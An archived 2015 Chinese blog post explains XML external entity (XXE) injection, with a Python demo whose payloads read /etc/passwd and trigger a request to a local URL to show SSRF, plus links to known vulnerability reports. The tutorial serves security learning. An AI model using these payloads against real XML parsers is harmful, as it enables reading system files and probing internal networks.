---
title: xml实体注入xxe
author: virusdefender
blog_name: virusdefender's blog
blog_url: https://strcpy.me/
source_url: https://strcpy.me/index.php/archives/268
published_at: '2015-05-28'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: '2015-05-28 xxe就是xml实体注入，先稍微就说一下XML entity: 借助XXE,攻击者可以实现任意文件读取,DOS拒绝服务攻击以及代理扫描内网等. 这里是一个Python的demo xml.test的文件内容是字符串Hello
  可以看到两个的回显分别是 其中下面的这个能看到实际请求了这个地址，还可能造...'
license: 版权归原作者所有
content_hash: sha256:f83e1eb0717bf7ab2f0eee9efb8e40ee2e7b8a29772aa2a01ea965a889997c9b
---

> **原文标题**：xml实体注入xxe
> **作者 / 博客**：virusdefender（[virusdefender's blog](https://strcpy.me/)）
> **原文链接**：<https://strcpy.me/index.php/archives/268>
> **发布日期**：2015-05-28 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

*2015-05-28*

xxe就是xml实体注入，先稍微就说一下XML entity:

> entity翻译为"实体"。它的作用类似word中的"宏"，也可以理解为DW中的模板，你可以预先定义一个entity，然后在一个文档中多次调用，或者在多个文档中调用同一个entity(XML定义了两种类型的entity。一种是我们这里说的普通entity，在XML文档中使用；另一种是参数entity，在DTD文件中使用。

借助XXE,攻击者可以实现任意文件读取,DOS拒绝服务攻击以及代理扫描内网等.

这里是一个Python的demo

```python
# coding=utf-8
import xml.sax

x = """<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE xdsec [
<!ELEMENT methodname ANY >
<!ENTITY xxe SYSTEM "file:///etc/passwd" >]>
<methodcall>
<methodname>&xxe;</methodname>
</methodcall>
"""

x1 = """<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE xdsec [
<!ELEMENT methodname ANY >
<!ENTITY xxe SYSTEM "http://127.0.0.1:8005/xml.test" >]>
<methodcall>
<methodname>&xxe;</methodname>
</methodcall>
"""

class MyContentHandler(xml.sax.ContentHandler):
    def __init__(self):
        xml.sax.ContentHandler.__init__(self)

    def startElement(self, name, attrs):
        self.chars = ""

    def endElement(self, name):
        print name, self.chars

    def characters(self, content):
        self.chars += content

parser = MyContentHandler()
print xml.sax.parseString(x, parser)
print xml.sax.parseString(x1, parser)
```

xml.test的文件内容是字符串`Hello`

可以看到两个的回显分别是

![QQ20150528-2@2x.png](./images/01.webp)

![QQ20150528-3@2x.png](./images/02.webp)

其中下面的这个能看到实际请求了这个地址，还可能造成ssrf

![QQ20150528-1@2x.png](./images/03.webp)

其实还有一个demo，可以将读取的文件发送出来，可以用于没有回显的场景下，作者是使用的php，我用Python但是暂时没测试成功，稍后再发出来。

wooyun上现有的典型漏洞

<http://www.wooyun.org/bugs/wooyun-2010-059911>

<http://www.wooyun.org/bugs/wooyun-2010-073321>

---

[#安全](https://strcpy.me/tags/%E5%AE%89%E5%85%A8/)
|
微信打赏 |
转载必须注明原文链接

![微信打赏二维码](./images/04.webp)

## 欢迎评论

昵称

邮箱

评论内容

提交
